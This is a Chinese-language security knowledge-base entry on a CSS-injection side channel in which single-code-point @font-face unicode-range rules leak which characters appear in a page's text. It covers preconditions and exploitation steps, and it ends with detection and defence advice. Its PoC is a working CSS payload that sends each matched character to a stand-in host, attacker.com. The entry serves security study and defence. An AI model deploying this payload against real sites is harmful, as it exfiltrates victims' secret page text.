---
id: web-generic-xs-leaks-css-unicode-range-charset-exfil
title: CSS @font-face unicode-range 字体按需下载：逐字符嗅探页面文本的字符集
type: scenario
domain: web
path: web/generic/xs-leaks
technique: css-unicode-range-charset-exfil
tags:
- web
- css-injection
- xs-leaks
- exfiltration
- font-face
- unicode-range
- charset
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1099
  verified_at: '2026-12-13T01:06:20+08:00'
  notes: 已对照原文9.1节核对：unicode-range 单码点 @font-face 按需下载、只得字符集无顺序与重复、PoC 与原文一致；未实测
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-css-unicode-range-charset-exfil/
draft: false
kb_aliases:
- unicode-range 外带
- 字体字符集泄露
- '@font-face 按字符加载'
- CSS 文本字符集嗅探
---

## 一句话结论

给每个候选字符定义一个 `@font-face`：用 `unicode-range: U+XX` 限定该字体只覆盖这个码点，并把 `src` 指向唯一 URL；再把这个字体族放到 `font-family` 列表首位，浏览器只会下载覆盖页面实际出现字符的字体，攻击者从字体请求日志即可得到目标元素文本中出现过哪些字符（不含顺序与重复次数）。

## 原理

- `unicode-range` 描述符限定一个 `@font-face` 覆盖的 Unicode 码点范围；浏览器在排版时按需下载“覆盖当前文本实际字符”的字体。若某个码点没有出现在被样式化的文本中，对应字体的 `src` 不会被请求。
- 把候选字符集（如 `0-9a-z`）每个字符映射到一个只含该码点的字体族，`src: url(https://attacker/?q=<char>)`；再给目标元素 `font-family: f1, f2, ..., fallback`。文本每出现一个候选字符，浏览器就向攻击者请求该字符对应的 URL——一次页面加载即可并行得到整个字符集。
- 与属性选择器外带的区别：它不受“秘密必须在属性里”的限制，可作用于元素文本节点；但 CSS 无法读取文本顺序，也感知不到重复字符，只能得到“字符集合”。
- 字符集结果可直接用于压缩后续逐位爆破的规则数，也可与滚动条/连字/字体高度等顺序 oracle 组合出完整文本。

## 触发条件

- 存在 CSS 注入，且注入的 `@font-face` 能被应用（`style-src` 允许内联样式或外部样式）。
- CSP `font-src`（或 `default-src`）允许攻击者域名。
- 目标文本位于可被 `font-family` 样式化的元素中（普通可见文本即可）。
- 无需用户交互；页面加载即触发字体下载。

## 利用步骤

1. 确认目标元素与可控的 CSS 注入点。
2. 为字符集中每个字符生成一个 `@font-face`：唯一字体族名、`src` 指向带该字符标记的攻击者 URL、`unicode-range` 为对应码点。
3. 给目标元素（或 `*`）应用字体列表：`font-family: f1, f2, f3, ..., 原字体`。
4. 受害者加载页面，攻击者从字体请求日志得到出现的字符集合。
5. 用得到的字符集缩小后续逐字符外带（属性选择器或字体 oracle）的候选范围；如需顺序/重复信息，叠加滚动条或连字类 oracle。

## PoC

```html
<style>
  @font-face { font-family: "f1"; src: url(https://attacker.com/?q=1); unicode-range: U+31; }
  @font-face { font-family: "f2"; src: url(https://attacker.com/?q=2); unicode-range: U+32; }
  @font-face { font-family: "f3"; src: url(https://attacker.com/?q=3); unicode-range: U+33; }
  @font-face { font-family: "fa"; src: url(https://attacker.com/?q=a); unicode-range: U+61; }
  @font-face { font-family: "fb"; src: url(https://attacker.com/?q=b); unicode-range: U+62; }
  @font-face { font-family: "fc"; src: url(https://attacker.com/?q=c); unicode-range: U+63; }
  div { font-size: 4em; font-family: f1, f2, f3, fa, fb, fc, sans-serif; }
</style>
Secret: <div>ca31a</div>
<!-- 攻击者收到 q=c、q=a、q=3、q=1 四次字体请求，得到字符集 {c,a,3,1} -->
```

```text
若目标文本为 ca31a：
  回连 q=c、q=a、q=3、q=1
  无法得知顺序（ca31a / a13ac ...）
  无法得知重复次数（a 出现两次只请求一次）
```

## 变体与关联

- 变体：`unicode-range` 也可配合 `src: local("字体名")` 做“存在该字符才用本地字体”的差分，但产生请求仍需外部 `url()` 或其它 oracle。
- 变体：字符集很大时可按区间分桶（`U+30-39` 一个字体）先粗测再细分，减少规则数。
- 关联：`[[web-generic-xs-leaks-css-font-height-first-line-scrollbar-exfil]]`（恢复顺序的字体高度 oracle）；`[[web-generic-xs-leaks-css-ligature-font-scrollbar-exfil]]`（连字宽度 oracle，可测重复与顺序）；`[[web-generic-xs-leaks-css-attribute-selector-exfil]]`（属性值逐位外带）。
- 边界：CSP 禁止攻击者域名作为字体源时无回连；文本未被样式化或浏览器延迟加载字体（如 `font-display`）可能导致部分请求缺失；只能得到集合，单独无法还原秘密。

## 检测与防御

- 检测：CSS 中出现成批 `@font-face` 指向陌生域名且 `unicode-range` 为单码点；同一页面加载触发多个仅查询参数不同的字体请求。
- 防御：CSS 注入防护（HTML 上下文编码、CSS 白名单）；`font-src` 与 `default-src` 限制外部域名；敏感文本避免渲染进可被任意样式化的 DOM。
